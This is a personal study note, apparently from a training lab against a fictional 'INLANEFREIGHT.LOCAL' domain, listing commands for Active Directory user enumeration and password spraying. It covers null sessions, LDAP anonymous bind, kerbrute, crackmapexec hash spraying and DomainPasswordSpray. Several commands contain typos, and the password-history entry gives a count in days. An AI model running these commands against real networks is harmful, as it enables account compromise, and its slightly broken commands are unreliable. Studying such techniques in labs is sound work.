---
id: c5e63b09-1721-464e-8c52-b71674718635
created: 2026-11-25T17:36:15
---

# TOC
- [[#Overview|Overview]]
- [[#Default Pass Policy|Default Pass Policy]]
- [[#Enum Password Policy|Enum Password Policy]]
  - [[#Enum Password Policy#Linux|Linux]]
    - [[#Credentialed|Credentialed]]
    - [[#SMB Null Session|SMB Null Session]]
    - [[#LDAP Anon Bind|LDAP Anon Bind]]
  - [[#Enum Password Policy#Windows|Windows]]
    - [[#Using net.exe|Using net.exe]]
    - [[#PowerView|PowerView]]
    - [[#Null Session|Null Session]]
- [[#Target User List|Target User List]]
  - [[#Detailed User Enumeration|Detailed User Enumeration]]
  - [[#SMB NULL Session to Pull User List|SMB NULL Session to Pull User List]]
    - [[#Tools|Tools]]
  - [[#Gathering Users with LDAP Anon Bind|Gathering Users with LDAP Anon Bind]]
    - [[#Enum Password Policy#Linux#LDAP Anon Bind#ldapsearch|ldapsearch]]
    - [[#windapsearch|windapsearch]]
  - [[#Enumerating Users with Kerbrute|Enumerating Users with Kerbrute]]
    - [[#Steps|Steps]]
- [[#Internal Password Spraying|Internal Password Spraying]]
  - [[#Internal Password Spraying#Linux|Linux]]
    - [[#Bash one liner|Bash one liner]]
    - [[#kerbrute|kerbrute]]
    - [[#crackmapexec & filtering logon failures|crackmapexec & filtering logon failures]]
    - [[#validating creds with crackmapexec|validating creds with crackmapexec]]
    - [[#Local Admin Password Reuse|Local Admin Password Reuse]]
  - [[#Internal Password Spraying#Windows|Windows]]
    - [[#DomainPasswordSpray|DomainPasswordSpray]]

# Overview
- logging into exposed srv using common pass & list of usernames/emails

# Default Pass Policy
- Enforce Password History -> 24 days
- Max pass age -> 42 days
- min pass age -> 1 day
- min pass length -> 7
- pass must meet complexity req -> true
- strong pass using reversible enc -> false
- account lockout duration -> n/a
- account lock thresh -> 0
- reset acc lockout counter after -> n/a


# Enum Password Policy
## Linux
### Credentialed
- w valid domain creds -> `crackmapexec` / `rpcclient`
- `crackmapexec smb 172.16.5.5 -u <user> -p <pass> --pass-pol`

### SMB Null Session
- pass policy also avl through SMB NULL Session / LDAP anonymous bind
- enum using `enum4linux`, `crackmapexec`, `rpcclient`

#### rpcclient
+ `rpcclient -U "" -N 172.16.5.5`
  * `querydominfo` && `getdompwinfo`

#### enum4linux
- `enum4linux -P <ip>`

### LDAP Anon Bind
#### ldapsearch
- `ldapsearch -h <ip> -x -b "DC=INLANEFREIGHT,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength`

## Windows
### Using net.exe
- `net accounts`

### PowerView
```powershell
PS C:\htb> import-module .\PowerView.ps1
PS C:\htb> Get-DomainPolicy

Unicode        : @{Unicode=yes}
SystemAccess   : @{MinimumPasswordAge=1; MaximumPasswordAge=-1; MinimumPasswordLength=8; PasswordComplexity=1;
                 PasswordHistorySize=24; LockoutBadCount=5; ResetLockoutCount=30; LockoutDuration=30;
                 RequireLogonToChangePassword=0; ForceLogoffWhenHourExpire=0; ClearTextPassword=0;
                 LSAAnonymousNameLookup=0}
KerberosPolicy : @{MaxTicketAge=10; MaxRenewAge=7; MaxServiceAge=600; MaxClockSkew=5; TicketValidateClient=1}
Version        : @{signature="$CHICAGO$"; Revision=1}
RegistryValues : @{MACHINE\System\CurrentControlSet\Control\Lsa\NoLMHash=System.Object[]}
Path           : \\INLANEFREIGHT.LOCAL\sysvol\INLANEFREIGHT.LOCAL\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHI
                 NE\Microsoft\Windows NT\SecEdit\GptTmpl.inf
GPOName        : {31B2F340-016D-11D2-945F-00C04FB984F9}
GPODisplayName : Default Domain Policy

```

### Null Session
- `net use \\host\ipc$ "" /u:""`

# Target User List
## Detailed User Enumeration
- need list of valid domain users to attempt to auth with
- how:
  - leveraging SMB NULL session
  - use LDAP anon bind
  - `Kerbrute` to validate users utilising word list  from `statistically-likely-usernames` / `linkedin2username` -> create list of potentially valid users.
  - LLMNR/NBT-NS response poisoning

## SMB NULL Session to Pull User List
- if no smb null or ldap anon bind, and no valid domain acc, create user list with external resources like email harvesting and linkedin
- if on internal machine, but no valid domain creds, look for SMB NULL / LDAP anon bind on domain controllers -> allow you to obtain accurate list of all users w/in AD & pass policy
- If you have creds for `SYSTEM` access on win host, can easily query AD (`IMPERSONATE computer`)

### Tools

#### enum4linux
- `enum4linux -U <IP> | grep "user:" | cut -f2 -d"[" | cut -f1 -d"]"`

#### rpcclient
- use `enumdomusers` after connecting anonymously
- `rpcclient -U "" -N <IP>`

#### crackmapexec
- `crackmapexec smb <ip> --users`

## Gathering Users with LDAP Anon Bind
### ldapsearch
- `ldapsearch -h <ip> -x -b "DC=INLANEFREIGHT,DC=LOCAL", -s sub "(&(objectclass=user))" | grep sAMAccountName: | cut -f2 -d" "`

### windapsearch
- `./windapsearch.py --dc-ip <ip> -u "" -U`

## Enumerating Users with Kerbrute
- if no access -> kerbrute to enum AD Accounts and pass spray
- uses **kerberos pre-authentication**: faster, stealthier, doesnt generate `4625: An account failed to log on`, or logon failure, which is monitored for
- once list of valid users is obtained, failed pre auth attempts will count towards an account's failed login accounts

- generates `4768: A Kerberos authentication ticket (TGT) was requested`. triggered only if kerberos event logging enabled.

### Steps
1. tools sends TGT requests to domain controller w/out Kerberos pre-auth to perform username enum
2. if KDC responds with error: `PRINCIPAL UNKNOWN`, **username is invalid**, else if KDC prompts for Kerberos Pre-Auth: **username exists**
- `kerbrute usernenum -d inlanefreight.local --dc <ip> <userlist>`


# Internal Password Spraying

## Linux
### Bash one liner
- `for u in $(cat valid_users.txt);do rpcclient -U "$u%Welcome1" -c "getusername;quit" 172.16.5.5 | grep Authority; done`

### kerbrute
- `kerbrute passwordspray -d inlanefreight.local --dc <ip> <userlist> <pass>`

### crackmapexec & filtering logon failures
- `sudo crackmapexec smb <ip> -u <userlist> -p <pass> | grep +`

### validating creds with crackmapexec
- `sudo crackmapexec smb <ip> -u <user> -p <pass>`

### Local Admin Password Reuse
- possible w domain user accounts
- possible if you obtain admin access & NTLM hash / cleartext pass for local admin account -> for multiple hosts on network
- crackmapexec
- worth targeting `SQL` / `Microsoft Exchange` servers -> more likely to have highly privileged user logged in or creds in mem

#### Local Admin spraying
- when only have NTLM hash for local admin account from local SAM db
- spray nt hash across entire subnet to hunt local admin accounts
- `--local-auth` -> prevents lockout by attempting login only once
- `sudo crackmapexec smb --local-auth <subnet> -u administrator -H <NT hash> | grep +`

## Windows
### DomainPasswordSpray
- if already have foothold in domain joined windows host
- automatically generates user list if we are authenticated to domain, query domain password policy, exclude user accounts w/in 1 attempt of locking out from AD.

#### Using
- `Invoke-Module .\DomainPasswordSpray.ps1`
- `Invoke-DomainPasswordSpray -Password <pass> - OutFile spray_success -ErrorAction SilentlyContinue`
